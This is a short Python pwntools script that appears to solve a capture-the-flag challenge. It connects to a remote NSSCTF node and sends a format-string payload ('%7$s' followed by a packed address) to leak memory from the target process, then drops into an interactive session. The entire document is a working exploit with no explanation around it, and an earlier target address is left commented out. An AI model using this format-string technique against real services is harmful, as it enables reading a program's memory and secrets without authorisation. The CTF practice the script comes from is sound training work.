from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
p = remote('node5.anna.nssctf.cn', '23428')

# payload = flat(b'%7$saaaa', p64(0x4040C0))
payload = flat(b'%7$saaaa', p64(0x4040A0))
p.sendline(payload)
p.interactive()